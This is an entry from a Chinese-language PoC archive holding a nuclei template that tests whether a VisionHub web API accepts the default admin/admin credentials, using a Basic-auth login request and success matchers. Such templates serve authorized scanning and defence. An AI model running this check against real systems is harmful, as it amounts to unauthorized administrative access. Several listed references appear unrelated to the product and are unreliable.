---
title: 'visionhub-default-login: VisionHub Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: VisionHub
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/visionhub/visionhub-default-login.yaml
biupoc_url: https://poc.biu.life/ti/WHxlVYb5vDtuH0Ic6XZeqLrWQ1aH7fB3nozpzQ_M7Udu2PYa4v9I5P64u6iKKD03Fx0_0z-dr7dtsM4GCpk
references:
- https://s4e.io/tools/visionhub-default-login-scanner
- https://visionhub.app/login?from_url=https%3A%2F%2Fvisionhub.app%2FDashboard
- https://visionhub.app/
- https://www.scribd.com/presentation/560530784/VisionHub-Operator-Training
- https://docs.modalai.com/voxl-vision-hub/
- https://visionhubinternational.com/login/
- https://all-visionhub.beer/
---

# visionhub-default-login: VisionHub Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/WHxlVYb5vDtuH0Ic6XZeqLrWQ1aH7fB3nozpzQ_M7Udu2PYa4v9I5P64u6iKKD03Fx0_0z-dr7dtsM4GCpk) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：VisionHub
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

VisionHub application default admin credentials were accepted.

## PoC

```yaml
id: visionhub-default-login

info:
  name: VisionHub Default Login
  author: Techryptic (@Tech)
  severity: high
  description: VisionHub application default admin credentials were accepted.
  reference:
    - https://www.qognify.com/products/visionhub/
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:L/I:L/A:L
    cvss-score: 8.3
    cwe-id: CWE-522
  metadata:
    max-request: 1
  tags: visionhub,default-login,vuln

http:
  - raw:
      - |
        POST /VisionHubWebApi/api/Login HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64(username + ':' + password)}}

    payloads:
      username:
        - admin
      password:
        - admin
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "Set-Cookie: admin"
        part: header

      - type: word
        words:
          - "Set-Cookie: adminer_key"
          - "Log into OpenMage Admin Page"
        part: response
        negative: true

      - type: status
        status:
          - 200
# digest: 4a0a00473045022000da8454706d086798e92a04f3191a3e992b96c6ce097cc0a62b945bbb3fbb8a022100f4fd4d9bfc39631ff1c33fc837a06fb74e1eec05ad1a23c2e50107f26f59a10f:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_visionhub-default-login-visionhub-default-login.yaml`](../../pocs/2025/2025_visionhub-default-login-visionhub-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/visionhub/visionhub-default-login.yaml
- https://s4e.io/tools/visionhub-default-login-scanner
- https://visionhub.app/login?from_url=https%3A%2F%2Fvisionhub.app%2FDashboard
- https://visionhub.app/
- https://www.scribd.com/presentation/560530784/VisionHub-Operator-Training
- https://docs.modalai.com/voxl-vision-hub/
- https://visionhubinternational.com/login/
- https://all-visionhub.beer/
